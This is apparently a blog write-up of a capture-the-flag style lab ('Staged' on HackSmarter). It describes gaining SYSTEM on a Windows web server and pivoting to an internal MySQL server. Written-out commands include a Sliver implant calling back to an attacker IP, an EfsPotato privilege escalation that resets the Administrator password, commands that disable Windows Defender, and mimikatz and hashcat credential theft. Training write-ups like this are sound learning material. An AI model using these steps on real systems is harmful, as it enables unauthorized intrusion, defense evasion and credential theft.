---
title: "A learning opporunity - Staged (HackSmarter)"
date: 2026-12-14T17:30:00-08:00
draft: false
tags: ["hacksmarter", "windows", "pivot", "sliver", "writeup"]
categories: ["Writeups"]
cover:
  image: "cover.png"
  relative: true
  alt: "XAMPP landing page on the Staged box"
ShowToc: true
TocOpen: false
summary: "A Medium HackSmarter box from Tyler Ramsbey."
---
Box Name: **Staged**

Author: **Tyler Ramsbey**

Box Difficulty: **Medium**

Our Objective and Scope:

```
You are a member of the **Hack Smarter Red Team** and have been assigned to perform a black-box penetration test against a client's critical infrastructure. The scope is strictly limited to the following hostnames:

- **web.hacksmarter:** Public-facing Windows Web Server (Initial Access Point). **Windows Defender is enabled.**
- **sqlsrv.hacksmarter:** Internal Linux MySQL Database Server.

The exercise is considered **complete** upon successfully retrieval the final flag from `sqlsrv.hacksmarter`

Any activity outside of these two hosts or their associated network interfaces is strictly prohibited.

##### [](https://www.hacksmarter.org/courses/5e8ff30a-d814-42c4-9b88-2f66f2592a8a/take/staged-medium#user-content-lab-starting-point)Lab Starting Point

During the beginning of the engagement, another operator exploited a file upload vulnerability, and they have provided you with a web shell.

http://web.hacksmarter/hacksmarter/shell.php?cmd=whoami
```

Our starting initial access is pretty cool, a potential shell already!

Before we get started on our box, let's create a new `tmux` session. 

```
tmux new -s Staged
```

We created four different terminals afterwards.

```
Ctrl + b and % for split in the middle (one to the right)
Ctrl +b and " to split horizontally (one below)
```

Tmux allows for multiple terminals in one window, and saves sessions.

We ran two port scans in the background while we attempt to look our initial compromise from our scope.

```
Web Server has: 80,443,3389
Linux SQL Server has: 22
```

![](staged-02.png)

Here's our landing page. We see `Apache, MariaDB, PHP, and Perl`.

Let's check out the shell that was uploaded.

![](staged-03.png)

Nice! It works. `j.smith` is user we should probably in mind. 

Right away I want to create a shell we can look at. Let's see what that is all about.

![](staged-04.png)

I see an upload.php! Can we upload?

![](staged-05.png)

Sweet! Yes we can.

Let's try this reverse windows php shell from ivan-sincek.

https://github.com/ivan-sincek/php-reverse-shell/blob/master/src/reverse/php_reverse_shell.php

Apparently this works for any type of OS. Good for exams!


Check our listener. 

![](staged-07.png)

Boom! Let's check privs.

![](staged-08.png)

We got SeImpersonatePrivilege. A good avenue for potato attacks! Let's try one. [GodPotato](https://github.com/BeichenDream/GodPotato) it is! 

Let's start our Python server.

![](staged-09.png)

Created C:\Temp directory.

Used our Invoke-WebRequest Powershell command to start the download.

```
iwr -uri ...
```

![](staged-10.png)

This ended up failing due to anti-virus. I should have known since our scope says Windows Defender is enabled.

Can we reach the Linux server on a possible SQL port?

![](staged-11.png)
Yes we can!

Let's try to get our implant over.

```
sudo systemctl start sliver
```

Go ahead and use `sliver` to start the program in the terminal.

Once you can type within the sliver environment, here's an implant I use from the Hack Smarter Sliver course. Uses MTLS communication.

```
generate --mtls 10.200.142.127:4444 --save ~/HackSmarter/Staged/implant --os windows
```

![](staged-12.png)

We serve it over on a python3 server.

We generate a listener in sliver also!

![](staged-13.png)

And it fails to launch due to the Windows Defender.

Let's keep enumerating.

Our IP Route table.

![](staged-14.png)

Here's a list of users on the machine.

![](staged-15.png)

Anyone able to run a Remote Desktop?

![](staged-16.png)

We have one Administrator.

![](staged-17.png)

I ended up trying..

1) Look for process run by users
2) Possible registry saves
3) Icacls on important files and directories
4) Scanning through all of the Apache  directory and subdirectories
5) Powershell command history
6) Enumerated group and users.
7) Enumerated C:\ drive for all possible file extensions that I could think (include conf, cert, bak, xml, ini, and more..)

And this is where I looked up a write-up. I was in the right direction - there is a way to use a version of a Potato attack!

Thanks to the write-up from [0xb0b](https://0xb0b.gitbook.io/writeups/hack-smarter-labs/2025/staged)

I was able to see this GitHub for this EfsPotato. Included [here](https://github.com/zcgonvh/EfsPotato)
Check 0xb0b's writeup for a more detailed version of what I am going to try and explain through my reading, but..

We are looking for a `csc` compiler. What is that?
According to Microsoft..

"**`csc.exe` is the official command-line C# compiler** included with Microsoft's .NET Framework and the .NET SDK"

And on the GitHub page by zcgonvh, we can see there is two possible different framework options too!

```
#for 4.x
csc.exe EfsPotato.cs -nowarn:1691,618
csc /platform:x86 EfsPotato.cs -nowarn:1691,618

#for 2.0/3.5
C:\Windows\Microsoft.Net\Framework\V3.5\csc.exe EfsPotato.cs -nowarn:1691,618
C:\Windows\Microsoft.Net\Framework\V3.5\csc.exe /platform:x86 EfsPotato.cs -nowarn:1691,618
```

And so from here we need to grab the `EfsPotato.cs` file,, by the way, dot cs files are C Sharp!

So we ended up using `git clone [url]` on to our box, started a Python server, and served it over.

```
python3 -m http.server 80
```

```
iwr -uri http:[IP]/File -o FileName
```

![](staged-18.png)

Looking at 0xb0b write-up again, they find the csc Framework in the directory `C:\Windows\Microsoft.Net\Framework\v4.0.30319`

So now we know to use that framework command in the 4.0.


```
C:\Windows\Microsoft.Net\Framework\v4.0.30319\csc.exe /platform:x86 EfsPotato.cs -nowarn:1691,618
```

![](staged-19.png)

Awesome! Looks like it compiled.

I want to try and change the password of the Administrator so we can turn off Windows Defender.

```
.\EfsPotato.exe "cmd /C net user Administrator Passsword123!"
```

![](staged-20.png)

I got an RDP session!

![](staged-21.png)

Turning off Windows Defender with these commands.

![](staged-22.png)

```
sc stop WinDefend
Set-MpPreference -DisableRealTimeMonitoring $true
```

We restarted our sliver and was able to connect to the host!

![](staged-23.png)

But how we can  we even login to the SQL server? We have no credentials. Let's check memory using mimikatz!

![](staged-24.png)

I, for some reason, had to add an exception Defender even though I turned it off? Strange.

Apparently I had an older verison of mimikatz as well, HUH?

![](staged-25.png)

Finally got it to work. Updated the binary and called it mimikatz2.

Nice, potential creds?

![](staged-26.png)

Let's run hashcat, the first one I used failed so let's add the NTLM hash module, 1000.

![](staged-27.png)

Nice! We got it.

Let's check the SQL, which is funny because it's running on Port 8080 on our machine instead of a normal port, because of the portfwd we used with Sliver.

```
portfwd add --remote [IP]
```

![](staged-28.png)

I was able to connect using `mysql` on my own machine.

```
mysql -h 127.0.0.1 -p 8080 -u p.richardson -p [PASS] --skip-ssl
```

You might get an error if you don't use --skip-ssl.

I tried to use `SHOW DATABASES;` to see what we could find.

![](staged-29.png)

I then proceeded to use the hacksmarer_db using `use hacksmarter_db;`

Followed by `show tables;`

We see a table called `final_config`.

I couldn't remember the syntax to read certain things, so I used `select * from final_config;`

And...

![](staged-30.png)

We got the flag! 

GG <3.

## What I learned / What to do

1) There's an obfuscated verison of GodPotato out there, I need to do **more Google research**! or have more tools in my bag.
2) **Don't overcomplicate things**! You see something, it's probably that. I went way too far out of the way after I saw SeImpersonatePrivilege
3) **Get more familiar with SQL syntax** so you can go through the database quickly.
4) **Keep your tools updated**, for instance, mimikatz binary did not work for a long time. \
5) Remember that **GodPotato / EfsPotato has a limited amount of characters**, so reverse shells should probably be executed via an actual binary instead of powershell command.